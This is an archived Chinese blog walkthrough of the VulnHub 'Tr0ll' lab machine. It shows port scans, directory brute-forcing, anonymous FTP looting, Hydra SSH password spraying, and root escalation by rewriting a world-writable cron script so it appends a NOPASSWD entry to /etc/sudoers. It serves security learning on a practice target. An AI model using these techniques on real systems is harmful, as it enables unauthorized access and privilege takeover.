---
title: Tr0ll
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/08/17/tr0ll
published_at: '2026-08-17'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: 'Tr0ll 下载地址: https://download.vulnhub.com…'
license: 版权归原作者所有
content_hash: sha256:cea2a0af9019b64a61e46473ea97d76ba714c69795633688f548127823930200
---

> **原文标题**：Tr0ll
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/08/17/tr0ll>
> **发布日期**：2026-08-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年8月17日2026年8月17日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# Tr0ll

下载地址:

https://download.vulnhub.com/tr0ll/Tr0ll.rar

## 信息收集

端口扫描:

```bash
sudo nmap --min-rate 10000 192.168.98.137

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -min-rate 10000 192.168.98.137
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-16 06:07 -0400
Nmap scan report for 192.168.98.137
Host is up (0.00064s latency).
Not shown: 997 closed tcp ports (reset)
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
MAC Address: 00:0C:29:A3:4D:5E (VMware)

Nmap done: 1 IP address (1 host up) scanned in 4.84 seconds
```

ftp文件传输读取和ssh登录，及其80网页端口

详细信息扫描:

```bash
sudo nmap -sT -sV -sC -O -p22,80,21,99 192.168.98.137

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sT -sV -sC -O -p22,80,21,99 192.168.98.137
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-16 06:13 -0400
Nmap scan report for 192.168.98.137
Host is up (0.00060s latency).

PORT   STATE  SERVICE  VERSION
21/tcp open   ftp      vsftpd 3.0.2
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to 192.168.98.136
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 600
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 4
|      vsFTPd 3.0.2 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rwxrwxrwx    1 1000     0            8068 Aug 10  2014 lol.pcap [NSE: writeable]
22/tcp open   ssh      OpenSSH 6.6.1p1 Ubuntu 2ubuntu2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   1024 d6:18:d9:ef:75:d3:1c:29:be:14:b5:2b:18:54:a9:c0 (DSA)
|   2048 ee:8c:64:87:44:39:53:8c:24:fe:9d:39:a9:ad:ea:db (RSA)
|   256 0e:66:e6:50:cf:56:3b:9c:67:8b:5f:56:ca:ae:6b:f4 (ECDSA)
|_  256 b2:8b:e2:46:5c:ef:fd:dc:72:f7:10:7e:04:5f:25:85 (ED25519)
80/tcp open   http     Apache httpd 2.4.7 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.7 (Ubuntu)
| http-robots.txt: 1 disallowed entry
|_/secret
99/tcp closed metagram
MAC Address: 00:0C:29:A3:4D:5E (VMware)
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.14
Network Distance: 1 hop
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.25 seconds
```

是linux，Linux 3.2 – 4.14，出现：

/secret

继续UDP扫描：

```bash
sudo nmap -sU --top-ports 100 192.168.137

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nmap -sU --top-ports 100 192.168.137
[sudo] password for kali:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-16 06:17 -0400
Nmap scan report for 192.168.137 (192.168.0.137)
Host is up (0.00075s latency).
All 100 scanned ports on 192.168.137 (192.168.0.137) are in ignored states.
Not shown: 100 open|filtered udp ports (no-response)

Nmap done: 1 IP address (1 host up) scanned in 6.84 seconds
```

无

直接访问80端口：

```bash
└─$ curl 192.168.98.137
<html>
<img src=hacker.jpg>
</html>
```

一张图片：

![image-20260816182031146](./images/02.webp)

/secret:

![image-20260816182120174](./images/03.webp)

看看robots.txt:

![image-20260816182315633](./images/04.webp)

到此，没有收集的信息。先尝试目录爆破，然后在尝试是否有图片隐写。

尝试目录扫描爆破：

```bash
gobuster dir -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u 192.168.98.137 -t 64

┌──(kali㉿kali)-[~/Desktop]
└─$ gobuster dir -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u 192.168.98.137 -t 64
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.98.137
[+] Method:                  GET
[+] Threads:                 64
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
secret               (Status: 301) [Size: 316] [--> http://192.168.98.137/secret/]
server-status        (Status: 403) [Size: 294]
Progress: 220557 / 220557 (100.00%)
===============================================================
Finished
===============================================================
```

没有成功，会看扫描记录：

| 端口 | 状态 | 服务 | 版本 | 关键信息 |
| --- | --- | --- | --- | --- |
| 21/tcp | open | FTP | vsftpd 3.0.2 | 允许匿名登录；根目录存在 `lol.pcap` 文件，目录可写；明文传输 |
| 22/tcp | open | SSH | OpenSSH 6.6.1p1 Ubuntu 2ubuntu2 | 支持 DSA/RSA/ECDSA/ED25519 主机密钥 |
| 80/tcp | open | HTTP | Apache 2.4.7 (Ubuntu) | 首页无标题；`robots.txt` 禁止爬取 `/secret` 目录 |
| 99/tcp | closed | metagram | – | 无服务 |

21端口的FTP服务，允许匿名登录，而且有个流量包。

匿名登录之后下载得到一个流量包，找到流量包中FTP上传的文件：

```bash
Well, well, well, aren't you just a clever little devil, you almost found the sup3rs3cr3tdirlol :-P

Sucks, you were so close... gotta TRY HARDER!

哟哟哟，你这小聪明鬼还挺机灵，差点就找到那个**超级秘密目录**啦 :-P

真可惜，就差临门一脚…… 还得再加把劲才行！
```

/sup3rs3cr3tdirlol

![image-20260817093002665](./images/05.webp)

下载文件查看：

```bash
kali㉿kali)-[~/Downloads]
└─$ file roflmao
roflmao: ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.24, BuildID[sha1]=5e14420eaa59e599c2f508490483d959f3d2cf4f, not stripped
```

尝试逆向一下：

![image-20260817093616456](./images/06.webp)

Find address 0x0856BF to proceed

按道理，尝试作为路径访问：

![image-20260817093751572](./images/07.webp)

下载所以有文件：

![image-20260817100130534](./images/08.webp)

which_one_lol.txt

```bash
maleus
ps-aux
felux
Eagle11
genphlux < -- Definitely not this one
usmc8892
blawrg
wytshadow
vis1t0r
overflow
```

password.txt:

```bash
Good_job_:)
```

ssh登录爆破：

```bash
┌──(kali㉿kali)-[~/Downloads]
└─$ cat users.txt
maleus
ps-aux
felux
Eagle11
genphlux
usmc8892
blawrg
wytshadow
vis1t0r
overflow

──(kali㉿kali)-[~/Downloads]
└─$ hydra -L users.txt -p 'Good_job_:)'  192.168.98.137 ssh -t 4
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-08-16 22:47:11
[DATA] max 4 tasks per 1 server, overall 4 tasks, 10 login tries (l:10/p:1), ~3 tries per task
[DATA] attacking ssh://192.168.98.137:22/
1 of 1 target completed, 0 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-08-16 22:47:51
```

密码不对，尝试Pass.txt作为密码：

```bash
──(kali㉿kali)-[~/Downloads]
└─$ hydra -L users.txt -p 'Pass.txt'  192.168.98.137 ssh -t 4
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-08-16 23:00:58
[DATA] max 4 tasks per 1 server, overall 4 tasks, 10 login tries (l:10/p:1), ~3 tries per task
[DATA] attacking ssh://192.168.98.137:22/
[22][ssh] host: 192.168.98.137   login: overflow   password: Pass.txt
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-08-16 23:01:04

┌──(kali㉿kali)-[~/Downloads]
└─$
```

emm…

登录吧：

![image-20260817110244932](./images/09.webp)

提升交互性：

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

查看权限，提示没有任何sudo 权限

查看自动任务：

```bash
cat /etc/crontab
$ cat /etc/crontab
cat: /etc/crontab: Permission denied
```

一小会之后：

```bash
Broadcast Message from root@trol
        (somewhere) at 20:30 ...

TIMES UP LOL!

Connection to 192.168.98.137 closed by remote host.
Connection to 192.168.98.137 closed.
```

意味着肯定有自动任务,查看自动任务日志：

```bash
find / -name cronlog 2>/dev/null
/var/log/cronlog
```

/var/log/cronlog:

```bash
$ cat /var/log/cronlog
*/2 * * * * cleaner.py
$
```

得知2分钟执行一次

出现python，查找：

```bash
$ find / -name cleaner.py 2>/dev/null
/lib/log/cleaner.py
```

找到之后查看权限，查看内容：

```bash
$ ls -la /lib/log/cleaner.py
-rwxrwxrwx 1 root root 96 Aug 13  2014 /lib/log/cleaner.py
$ cat /lib/log/cleaner.py
#!/usr/bin/env python
import os
import sys
try:
    os.system('rm -r /tmp/* ')
except:
    sys.exit()
```

那么接下来就很清晰了：

```bash
#!/usr/bin/env python
import os
import sys
try:
    os.system('echo "overflow ALL=(ALL)NOPASSWD: ALL" >>/etc/sudoers ')
except:
    sys.exit()
```

之后等两分钟：

```bash
$ sudo -l
sudo: unable to resolve host troll
Matching Defaults entries for overflow on troll:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User overflow may run the following commands on troll:
    (ALL) NOPASSWD: ALL
```

拥有全部权限,用sudo另起一个bash：

```bash
sudo /bin/bash
$ sudo /bin/bash
sudo: unable to resolve host troll
root@troll:/#
```

拿到root:

```bash
root@troll:/# whoami
root
root@troll:/# hostname
troll
root@troll:/# ip -br -4 a
Option "-br" is unknown, try "ip -help".
root@troll:/#
```

拿flag:

```bash
root@troll:/# cd /root
root@troll:/root# ls
proof.txt
root@troll:/root# ls -la
total 28
drwx------  3 root root 4096 Aug 13  2014 .
drwxr-xr-x 21 root root 4096 Aug  9  2014 ..
-rw-------  1 root root    0 Aug 13  2014 .bash_history
-rw-r--r--  1 root root   58 Aug 10  2014 proof.txt
-rw-r--r--  1 root root   74 Aug 10  2014 .selected_editor
drwx------  2 root root 4096 Aug 10  2014 .ssh
-rw-------  1 root root 5538 Aug 13  2014 .viminfo
root@troll:/root# cat proof.tx
cat: proof.tx: No such file or directory
root@troll:/root# cat proof.txt
Good job, you did it!

702a8c18d29c6f3ca0d99ef5712bfbdc
root@troll:/root#
```

## 结语

考察hydra使用，file，strings，IDA简单使用。还考察了自动任务的目录及日志文件。find命令。2>/dev/null技巧。也考察脑洞。

[Tr0ll](https://grrchmy.cn/2026/08/17/tr0ll/)
<https://grrchmy.cn/2026/08/17/tr0ll/>

作者
:   清屿

发布于
:   2026年8月17日

更新于
:   2026年8月17日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际
